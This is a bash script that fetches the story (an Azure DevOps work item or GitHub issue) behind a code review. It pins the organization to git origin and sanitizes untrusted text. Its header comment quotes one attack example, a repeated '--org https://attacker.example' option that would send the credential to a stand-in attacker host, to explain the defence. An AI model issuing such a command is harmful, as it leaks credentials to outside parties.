#!/usr/bin/env bash
set -euo pipefail

# fetch-story.sh — Fetch the story behind a review (an Azure DevOps work item
# or a GitHub issue) and print its text. /deep-review Step 1c runs it through
# `resolve-pr.sh --fetch-story`, with the WORKITEM_KIND and WORKITEM_ID that
# resolve-pr.sh reported, so a runner that allows only the resolver can read
# the story too.
#
# Usage:
#   bash fetch-story.sh workitem <id>
#   bash fetch-story.sh issue <number>
#
# THE ARGUMENTS ARE THE KIND AND THE NUMBER, AND NOTHING ELSE. There is no
# --org, --repo or URL parameter, on purpose. The organization or repository is
# derived here from `git remote get-url origin`, through lib-remote.sh's
# fail-closed parser, and the CLI is always called with that value:
#
#   az boards work-item show --id <id> --org <org from origin> --detect false
#   gh issue view <number> --repo github.com/<owner/repo from origin>
#
# Why: az and gh honour the LAST occurrence of a repeated option, so an allow
# rule like `az boards work-item show --org <pinned> *` also matches
# `... --org <pinned> --org https://attacker.example` and sends the credential
# there. This script refuses any argument beyond the two above, so nothing a
# caller writes reaches the CLI's argv except a number. The host is fixed:
# dev.azure.com or <org>.visualstudio.com for az (`--detect false` stops az
# probing the repository's remotes), github.com for gh (the `github.com/`
# prefix overrides GH_HOST). WHICH organization or repository on that host is
# whatever the repository's own git configuration says origin is (the working
# directory, GIT_DIR, url.<base>.insteadOf), not anything in the arguments.
#
# The answer is checked too, not only the request: the returned item must
# carry the requested number at the URL path an item of that kind has, and the
# URL must name origin's organization (ADO) or origin's repository (GitHub). A
# pull request number given as an issue, an issue transferred to another
# repository, and a repository renamed since origin was set are all refused.
#
# Output (stdout, only on success):
#   KIND=workitem|issue
#   ID=<n>
#   ORG=<org url>             (workitem only)
#   REPO=<owner>/<repo>       (issue only)
#   URL=<url>                 the item's own URL, as the API returned it
#   TYPE=<work item type>     (workitem only)
#   STATE=<state>
#   TITLE=<title>
#   --- DESCRIPTION ---
#   | <text>
#   --- ACCEPTANCE CRITERIA ---   (workitem only)
#   --- REPRO STEPS ---           (workitem only; where a Bug keeps its story)
#   --- LABELS ---                (issue only; one label per line)
#   --- COMMENTS ---              (issue only; criteria often live here)
#   --- END ---
#
# Header values are single-line: newlines and tabs in them become spaces.
# Every line of a section's text is prefixed with '|', so a line at column 0 is
# always one this script wrote and the text cannot forge a section marker. A
# section with no text prints `(empty)` at column 0 (text that says "(empty)"
# prints as `| (empty)`). In headers and sections alike, control characters
# (C0 except tab in sections, DEL, C1), the line and paragraph separators
# U+2028/U+2029 and the bidirectional marks and overrides are replaced with
# U+FFFD, so the text cannot move the terminal cursor or reorder what is
# displayed. ADO's Description, Acceptance Criteria and Repro Steps are HTML,
# printed as stored. The title, labels and all section text are written by
# other people: untrusted data.
#
# Errors go to stderr and the exit status is non-zero: 2 for a usage error,
# 1 for anything else (no origin, or one git cannot read or this script does
# not recognise; a kind that does not match the host; a missing CLI; a failed
# lookup, including a CLI that wanted to prompt, since stdin is /dev/null; an
# answer that fails the checks). Nothing is printed on stdout unless the fetch
# succeeded.
#
# Bash 3.2 compatible (macOS): no ${var,,}, mapfile or associative arrays.

EXIT_FAILURE=1
EXIT_USAGE=2

usage() {
    echo "Usage: bash fetch-story.sh workitem <id>" >&2
    echo "       bash fetch-story.sh issue <number>" >&2
    exit "$EXIT_USAGE"
}

# ── Shared remote parsing ────────────────────────────────────────────
# Located from BASH_SOURCE, as resolve-pr.sh does: the script runs by absolute
# path from a plugin directory, and in CI from a staged read-only copy.
SCRIPT_DIR=$(CDPATH='' cd -- "$(dirname -- "${BASH_SOURCE[0]}")" && pwd)
if [[ ! -r "$SCRIPT_DIR/lib-remote.sh" ]]; then
    echo "Error: lib-remote.sh not readable beside fetch-story.sh (looked in $SCRIPT_DIR)." >&2
    echo "The plugin install is incomplete — reinstall or re-sync it." >&2
    exit "$EXIT_FAILURE"
fi
# shellcheck source=lib-remote.sh
. "$SCRIPT_DIR/lib-remote.sh"

# Existence is not integrity: an interrupted copy loads without error and is
# missing functions. Check every function this script calls, directly or
# through another.
for _fn in host_matches split_remote redact_remote host_kind ado_url_org \
           equals_ignoring_case ado_parse_remote ado_org_name ado_org_url \
           url_after_host url_owner_repo is_github_name reference_scope \
           urls_same_scope; do
    if ! declare -F "$_fn" >/dev/null 2>&1; then
        echo "Error: lib-remote.sh loaded but does not define '$_fn' — the file is incomplete." >&2
        echo "The plugin install is incomplete — reinstall or re-sync it." >&2
        exit "$EXIT_FAILURE"
    fi
done
unset _fn

# ── Arguments ────────────────────────────────────────────────────────

[[ $# -eq 2 ]] || usage
KIND="$1"
ID="$2"
case "$KIND" in
    workitem|issue) ;;
    *) usage ;;
esac
# A positive decimal number of at most 10 digits, no leading zero. Spelled out
# rather than [0-9], whose meaning in a bracket depends on the locale. The
# value is not echoed: it is caller text and may hold control characters.
case "$ID" in
    ''|0*|*[!0123456789]*|???????????*)
        echo "Error: the second argument must be a work item or issue number (1 to 10 digits, no leading zero)." >&2
        usage ;;
esac

# ── Helpers ──────────────────────────────────────────────────────────

ERR_FILE=""
cleanup() {
    if [[ -n "$ERR_FILE" ]]; then
        rm -f "$ERR_FILE"
    fi
}
trap cleanup EXIT
trap 'cleanup; exit 130' INT
trap 'cleanup; exit 143' TERM
ERR_FILE=$(mktemp)

die() {
    echo "Error: $1" >&2
    exit "$EXIT_FAILURE"
}

die_with_stderr() {
    echo "Error: $1" >&2
    if [[ -s "$ERR_FILE" ]]; then
        sed 's/^/  /' "$ERR_FILE" >&2
    fi
    exit "$EXIT_FAILURE"
}

require_cli() {
    if ! command -v "$1" >/dev/null 2>&1; then
        die "'$1' is required to fetch this story, but it is not on PATH."
    fi
}

# The byte sequences replaced in untrusted text: C0 controls except tab and
# newline (each caller decides those), DEL, the C1 controls (U+0080-U+009F),
# U+2028/U+2029, and the bidirectional marks, embeddings, overrides and
# isolates (U+061C, U+200E/F, U+202A-E, U+2066-9). Built once, without forks.
# Matched byte-wise under LC_ALL=C: in UTF-8 each sequence can only ever be
# that character, since a lead byte never follows a continuation byte inside
# another character.
UNSAFE=()
for _i in 1 2 3 4 5 6 7 8 11 12 13 14 15 16 17 18 19 20 21 22 23 24 25 26 27 28 29 30 31 127; do
    printf -v _h '%02x' "$_i"
    printf -v _c "\\x$_h"
    UNSAFE[${#UNSAFE[@]}]="$_c"
done
for _i in 128 129 130 131 132 133 134 135 136 137 138 139 140 141 142 143 \
          144 145 146 147 148 149 150 151 152 153 154 155 156 157 158 159; do
    printf -v _h '%02x' "$_i"
    printf -v _c "\\xc2\\x$_h"
    UNSAFE[${#UNSAFE[@]}]="$_c"
done
for _h in 'e2\x80\x8e' 'e2\x80\x8f' 'e2\x80\xa8' 'e2\x80\xa9' 'e2\x80\xaa' \
          'e2\x80\xab' 'e2\x80\xac' 'e2\x80\xad' 'e2\x80\xae' 'e2\x81\xa6' \
          'e2\x81\xa7' 'e2\x81\xa8' 'e2\x81\xa9' 'd8\x9c'; do
    printf -v _c "\\x$_h"
    UNSAFE[${#UNSAFE[@]}]="$_c"
done
unset _i _h _c
REPLACEMENT=$'\xef\xbf\xbd'

# Sets _clean to $1 with every UNSAFE sequence replaced. A global rather than
# printed output, so a long description costs no fork per line.
sanitize() {
    local LC_ALL=C c
    _clean="$1"
    for c in "${UNSAFE[@]}"; do
        _clean="${_clean//"$c"/$REPLACEMENT}"
    done
}

# A header value: newlines and tabs become spaces, then sanitized.
one_line() {
    local v="$1"
    v="${v//$'\n'/ }"
    v="${v//$'\t'/ }"
    sanitize "$v"
    printf '%s' "$_clean"
}

# Splits $1 on the separator $2 into FIELDS, counting them in FIELD_COUNT
# (counted by hand: ${#FIELDS[@]} on an empty array trips `set -u` on some
# bash versions).
split_fields() {
    local rest="$1" sep="$2"
    FIELDS=()
    FIELD_COUNT=0
    while [[ "$rest" == *"$sep"* ]]; do
        FIELDS[FIELD_COUNT]="${rest%%"$sep"*}"
        FIELD_COUNT=$((FIELD_COUNT + 1))
        rest="${rest#*"$sep"}"
    done
    FIELDS[FIELD_COUNT]="$rest"
    FIELD_COUNT=$((FIELD_COUNT + 1))
}

# The section header at column 0, then each line of the text behind '|'.
print_section() {
    local name="$1" text="$2" line
    printf -- '--- %s ---\n' "$name"
    if [[ -z "$text" ]]; then
        printf '(empty)\n'
        return 0
    fi
    while IFS= read -r line || [[ -n "$line" ]]; do
        sanitize "$line"
        if [[ -n "$_clean" ]]; then
            printf '| %s\n' "$_clean"
        else
            printf '|\n'
        fi
    done <<< "$text"
}

# ── Origin ───────────────────────────────────────────────────────────

# git's own error is kept: "dubious ownership" or "not a git repository" is the
# actionable fact, and folding it into "no origin" would hide it.
if ! REMOTE_URL=$(git remote get-url origin 2>"$ERR_FILE"); then
    if grep -qi 'no such remote' "$ERR_FILE"; then
        die "this repository has no origin remote, so there is no organization or repository to fetch the story from."
    fi
    die_with_stderr "could not read the origin remote."
fi
[[ -n "$REMOTE_URL" ]] || die "the origin remote has no URL."
HOST=$(host_kind "$REMOTE_URL")
SAFE_REMOTE=$(redact_remote "$REMOTE_URL")

if [[ "$KIND" == "workitem" && "$HOST" != "azdo" ]]; then
    die "a work item can only be fetched for an Azure DevOps origin; origin is $SAFE_REMOTE"
fi
if [[ "$KIND" == "issue" && "$HOST" != "github" ]]; then
    die "an issue can only be fetched for a GitHub origin; origin is $SAFE_REMOTE"
fi

# The CLI joins the fields with this separator, and the script splits on it.
# What makes a separator inside the text harmless is the field-count check
# after the split: one extra separator means one extra field, and the answer
# is refused rather than mis-split. The random part only keeps ordinary text
# from tripping that check; $RANDOM is not a secret, so it is not a defence.
# Hex digits and '@' only, so the value is the same inside a JMESPath or jq
# string literal as outside it.
printf -v SEP '@@FS-%04x%04x%04x%04x@@' "$RANDOM" "$RANDOM" "$RANDOM" "$RANDOM"

# ── Azure DevOps work item ───────────────────────────────────────────

if [[ "$KIND" == "workitem" ]]; then
    ORG=$(ado_org_url "$REMOTE_URL") \
        || die "could not derive an Azure DevOps organization from origin: $SAFE_REMOTE"
    ORG_NAME=$(ado_org_name "$REMOTE_URL") \
        || die "could not derive an Azure DevOps organization from origin: $SAFE_REMOTE"
    require_cli az

    # One call, one string. join() accepts only strings, so every value goes
    # through to_string(); not_null() turns an absent field into '' first,
    # since to_string(null) is the text "null". No --fields: a field the
    # process does not define (Acceptance Criteria in the Basic process) would
    # fail the whole request. The query has no spaces and none of the
    # characters cmd.exe treats specially (| & < > ^), because on Windows az is
    # az.cmd and its command line passes through cmd.exe.
    QUERY="join('$SEP',[to_string(id),url"
    for _field in System.WorkItemType System.State System.Title System.Description \
                  Microsoft.VSTS.Common.AcceptanceCriteria Microsoft.VSTS.TCM.ReproSteps; do
        QUERY="$QUERY,to_string(not_null(fields.\"$_field\",''))"
    done
    unset _field
    QUERY="$QUERY])"

    if ! OUT=$(az boards work-item show --id "$ID" --org "$ORG" --detect false \
            --query "$QUERY" -o tsv </dev/null 2>"$ERR_FILE"); then
        die_with_stderr "could not fetch work item $ID from $ORG."
    fi
    # az on Windows writes CRLF.
    OUT="${OUT//$'\r'/}"
    split_fields "$OUT" "$SEP"
    [[ "$FIELD_COUNT" -eq 8 ]] \
        || die "the answer for work item $ID from $ORG was not in the expected form ($FIELD_COUNT fields, expected 8)."

    [[ "${FIELDS[0]}" == "$ID" ]] \
        || die "asked $ORG for work item $ID and got another item back."
    ITEM_URL="${FIELDS[1]}"
    URL_ORG=$(ado_url_org "$ITEM_URL") \
        || die "work item $ID came back with a URL outside Azure DevOps: $(one_line "$ITEM_URL")"
    if ! equals_ignoring_case "$URL_ORG" "$ORG_NAME"; then
        die "work item $ID came back from organization '$URL_ORG', not origin's '$ORG_NAME'."
    fi
    if ! host_matches "$ITEM_URL" "*/_apis/wit/workItems/$ID"; then
        die "work item $ID came back with a URL that is not that work item's: $(one_line "$ITEM_URL")"
    fi

    printf 'KIND=workitem\n'
    printf 'ID=%s\n' "$ID"
    printf 'ORG=%s\n' "$ORG"
    printf 'URL=%s\n' "$(one_line "$ITEM_URL")"
    printf 'TYPE=%s\n' "$(one_line "${FIELDS[2]}")"
    printf 'STATE=%s\n' "$(one_line "${FIELDS[3]}")"
    printf 'TITLE=%s\n' "$(one_line "${FIELDS[4]}")"
    print_section "DESCRIPTION" "${FIELDS[5]}"
    print_section "ACCEPTANCE CRITERIA" "${FIELDS[6]}"
    print_section "REPRO STEPS" "${FIELDS[7]}"
    printf -- '--- END ---\n'
    exit 0
fi

# ── GitHub issue ─────────────────────────────────────────────────────

# url_owner_repo admits only plain GitHub names, so the value cannot carry a
# host or a URL into --repo.
SLUG=$(url_owner_repo "$REMOTE_URL") \
    || die "could not derive owner/repo from origin: $SAFE_REMOTE"
require_cli gh

JQ='[(.number|tostring), .url, .state, .title, ([.labels[].name]|join("\n")), (.body // ""),'
JQ="$JQ"' ([.comments[] | "@" + (.author.login // "ghost") + " (" + (.createdAt // "") + "):\n" + (.body // "")] | join("\n\n"))]'
JQ="$JQ | join(\"$SEP\")"

if ! OUT=$(gh issue view "$ID" --repo "github.com/$SLUG" \
        --json number,url,state,title,labels,body,comments \
        --jq "$JQ" </dev/null 2>"$ERR_FILE"); then
    die_with_stderr "could not fetch issue #$ID from github.com/$SLUG."
fi
OUT="${OUT//$'\r'/}"
split_fields "$OUT" "$SEP"
[[ "$FIELD_COUNT" -eq 7 ]] \
    || die "the answer for issue #$ID from github.com/$SLUG was not in the expected form ($FIELD_COUNT fields, expected 7)."

[[ "${FIELDS[0]}" == "$ID" ]] \
    || die "asked github.com/$SLUG for issue #$ID and got another issue back."
ITEM_URL="${FIELDS[1]}"
# An unreadable URL is told apart from another repository's first:
# urls_same_scope answers 1 for both, and calling an unreadable URL "a
# transferred issue" would be a confident false statement.
if ! ITEM_PATH=$(url_after_host "$ITEM_URL") \
        || ! url_owner_repo "$ITEM_URL" >/dev/null \
        || ! host_matches "$ITEM_URL" 'https://github.com/*'; then
    die "issue #$ID came back with a URL that could not be read as a github.com URL: $(one_line "$ITEM_URL")"
fi
SCOPE_RC=0
urls_same_scope "$ITEM_URL" "$REMOTE_URL" github || SCOPE_RC=$?
case "$SCOPE_RC" in
    0) ;;
    1) die "issue #$ID came back from $(one_line "$ITEM_URL"), not github.com/$SLUG. The issue was transferred, or the repository was renamed and origin still has the old name; if renamed, update origin with 'git remote set-url origin <new url>'." ;;
    *) die "origin could not be compared with the URL issue #$ID came back with: $(one_line "$ITEM_URL")" ;;
esac
# gh issue view also answers for a pull request number, with a /pull/ URL.
if [[ "${ITEM_PATH#*/*/}" != "issues/$ID" ]]; then
    if [[ "${ITEM_PATH#*/*/}" == "pull/$ID" ]]; then
        die "#$ID in github.com/$SLUG is a pull request, not an issue."
    fi
    die "issue #$ID came back with a URL that is not that issue's: $(one_line "$ITEM_URL")"
fi

printf 'KIND=issue\n'
printf 'ID=%s\n' "$ID"
printf 'REPO=%s\n' "$SLUG"
printf 'URL=%s\n' "$(one_line "$ITEM_URL")"
printf 'STATE=%s\n' "$(one_line "${FIELDS[2]}")"
printf 'TITLE=%s\n' "$(one_line "${FIELDS[3]}")"
print_section "DESCRIPTION" "${FIELDS[5]}"
print_section "LABELS" "${FIELDS[4]}"
print_section "COMMENTS" "${FIELDS[6]}"
printf -- '--- END ---\n'
